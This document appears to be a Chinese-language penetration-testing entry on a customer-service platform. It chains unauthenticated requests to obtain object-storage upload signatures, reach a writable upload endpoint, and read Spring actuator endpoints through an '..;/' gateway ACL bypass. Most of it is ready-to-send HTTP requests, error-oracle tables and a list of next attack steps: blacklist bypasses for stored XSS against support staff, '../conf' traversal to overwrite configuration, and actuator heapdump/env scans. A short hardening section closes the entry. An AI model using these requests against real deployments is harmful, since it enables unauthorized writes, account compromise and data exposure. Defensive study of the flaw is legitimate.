# OCS 在线客服中台：未授权签发对象存储上传签名 → 可写上传端点（仅扩展名/内容黑名单）

> 同族条目：`ocs-在线客服中台-访客会话越权读取-vid-idor`（id=190）讲同一套 `/api/v1/v/*` 调用链与 vid IDOR，
> 本条目只补"上传侧"：`oss/pro-sn` → `/api/v1/f/wj/pro-tr` 的签名签发与写入判定。
> 上传协议取自访客 SPA 打包文件的 `postFormSelf` / `uploadFile2S3Pro` 函数。

## 0. 资产拓扑

```
<访客前端 SPA 域名>/index?key=<CID>        ← 公开分享 key，任何人可见
        │
        ├─ POST <API-HOST>/api/v1/v/init        → tk / vid / cp.id / fs
        ├─ GET  <API-HOST>/api/v1/v/oss/pro-sn  → sn / et / ul / ulw / dir   (只需 x-v-token)
        └─ GET  <API-HOST>/api/v1/v/oss/sign    → 同上，另一条签发路由

<上传域 ul> ← ulw[] 中任一域名（Host 白名单）
        └─ POST /api/v1/f/wj/pro-tr
           POST /api/v1/f/wj/tr
```

要点：**API 域与上传域是两套主机**，上传域是对象存储前置网关，只认 `sign` + `expTime` 两个头。

## 1. 取访客 token（零凭据）

```http
POST /api/v1/v/init HTTP/1.1
Host: <API-HOST>
Content-Type: application/json

{"cid":"<CID-KEY>","vid":""}
```

```json
{"code":200,"data":{"tk":"<X-V-TOKEN>","vid":"<snowflake>","fs":"s3pro","cid":"<CP.ID>"}}
```

- `cid` 用公开 key；`vid` 传空串 = 新建访客。
- `fs` 是存储后端标记，`s3pro` 走对象存储预签名分支（其它值有直传分支，别混用）。

## 2. 未授权签发上传签名

```http
GET /api/v1/v/oss/pro-sn?cid=<CP.ID> HTTP/1.1
Host: <API-HOST>
x-v-token: <X-V-TOKEN>
```

```json
{"code":200,"data":{
  "cid":"<CP.ID>",
  "dir":"c-chat",
  "et":"<13 位毫秒时间戳>",
  "og":1,
  "sn":"<64 hex>",
  "ul":"<桶/下载域名>",
  "ulw":["<上传域名 1>","<上传域名 2>"]
}}
```

- **判据**：同一请求不带 `x-v-token` → `{"code":401,"msg":"暂未登录或token已经过期"}`。带任意访客 token 就 200 ⇒ 签发接口未做身份校验。
- 签名只含 `sn` + `et`，**不绑定文件名**；`og`（原图？）与 `dir` 由客户端回传，说明服务端信任客户端给的目录。
- `cid` 必须是 `cp.id`（数字租户 id），不是第 1 步的 key，填错统一 `{"code":500,"msg":"操作失败"}`。
- 备选路由 `/api/v1/v/oss/sign` 行为一致；有 `qn/list` 之类的 `/api/v1/v/*` 也可用同一 token 复用。

## 3. 打上传端点（验签 + 黑名单判定）

先探存在性：

```http
GET /api/v1/f/wj/pro-tr HTTP/1.1
Host: <ULW 中的上传域名>
```

→ `500 {"code":500,"message":"Request method 'GET' not supported"}`（Spring 方法不支持，说明路由存在）

再验“签名是否真的通过”，用**缺参**做 oracle：

```http
POST /api/v1/f/wj/pro-tr HTTP/1.1
Host: <ULW 中的上传域名>
sign: <sn>
expTime: <et>
If-None-Match: *
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="file"; filename="probe.txt"
...
--B
Content-Disposition: form-data; name="cid"

<CP.ID>
--B
Content-Disposition: form-data; name="dir"

c-chat
--B
Content-Disposition: form-data; name="og"

1
--B
Content-Disposition: form-data; name="fg"

0
--B--
```

**三级判据**：

| 现象 | 含义 |
|---|---|
| `500 Required String parameter 'fn' is not present` | `sign`/`expTime` 已通过签名校验，进入参数绑定 |
| `200 {"code":30001,"message":"文件黑名单"}` | 签名、桶、目录全部校验通过，**只被扩展名/内容黑名单挡下** |
| `200 {"code":0,...}` + 对象路径/URL | 真写入成功（本次未达成） |

把 `fn` 补上（`fn=probe.txt`）即得到 30001。`fn` 是落盘文件名，与 multipart 里的 `filename` 分开传，两个都要有。

## 4. 失败原因速查

| 现象 | 原因 |
|---|---|
| `{"code":500,"msg":"操作失败"}` | `cid` 用了分享 key 而不是 `cp.id` |
| `{"code":401,"msg":"暂未登录或token已经过期"}` | token 放 query 而非 header `x-v-token`，或 token 已过期（重新 init） |
| `500 Required String parameter 'fn' is not present` | 正常，说明签名已通，把 `fn` 补上 |
| `code=30001` | 黑名单命中（扩展名或内容），**不是签名错误** |
| 403 / 证书错误 / 连接被重置 | 上传域 Host 用的是 IP 或不在 `ulw[]` 里；必须用 `ulw` 域名走 SNI |
| `500` 且带 Spring 栈 | 字段名拼错（`file/cid/dir/og/fg/fn` 六个） |

## 5. 下一步（以下均未验证，按成本排序）

1. **扩展名黑名单绕过**：已确认 `.txt` 被拒。候选按命中率排：`.html .htm .svg .js .json .xml`（客服聊天附件目录若同源可渲染 → 存储型 XSS）、大小写变形（`.TXT` → 说明黑名单是大小写敏感 or 不敏感，可据此判断实现）、双后缀（`x.html.txt`）、尾部点/空格（Windows 落地主机时：实测上传机为独立网关，落地端未知）、`%2e`/`;`/`..` 截断。
2. **内容黑名单 vs 扩展名黑名单要分开判**：用同一后缀（如 `.png`）换内容（纯文本 / `<?php` / `<script>`）对照，能区分服务端是按 magic bytes 还是按关键字扫。
3. **`dir` 可控**：签名返回 `dir=c-chat`，但请求体里的 `dir` 由客户端给。若 `dir`/`fn` 直接拼存储 key，可试 `../conf`（源码里白标配置目录）覆盖配置文件 —— 本次**未验证**，属推测，别当结论用。
4. **回调给客服端**：`c-chat`/`i-chat` 是客服/访客聊天附件目录，一旦写入 HTML/SVG 且附件域名可直读，攻击面从"上传"升级为"打客服浏览器"（客服后台天然带高权限会话）。这条比 getshell 更现实。

## 6. 附录：同实例的 ACL 前缀绕过（已实测）

```http
GET /api/v1/v/..;/..;/../actuator/health HTTP/1.1
Host: <API-HOST>
```

→ `200 {"status":"UP"}`，`Content-Type: application/vnd.spring-boot.actuator.v3+json`
对照：同一 `/actuator/health` 不带穿越 → `HTTP 000`（连接被网关直接断）。

含义：网关 ACL 按**字面路径前缀**放行 `/api/v1/v/*`，Spring 收到的却是归一化后的 `/actuator/health`。同一手法可扫 `/actuator/env`、`/actuator/heapdump`、`/v3/api-docs` 等，本次未继续深入。

## 7. 加固建议（给防守方）

- `oss/pro-sn`、`oss/sign` 必须绑定 `x-v-token` 对应的 vid，并把 `fn`/`dir` 纳入签名范围（现签名不含文件名 = 签名可任意迁移到任意对象）。
- 上传端点改为白名单 + 服务端重命名（uuid + 固定后缀），不要依赖黑名单。
- 附件域名与客服后台做 origin 隔离，附件响应强制 `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`。
- 网关 ACL 按归一化后的路径匹配，或直接用 Spring Security 在应用层做鉴权。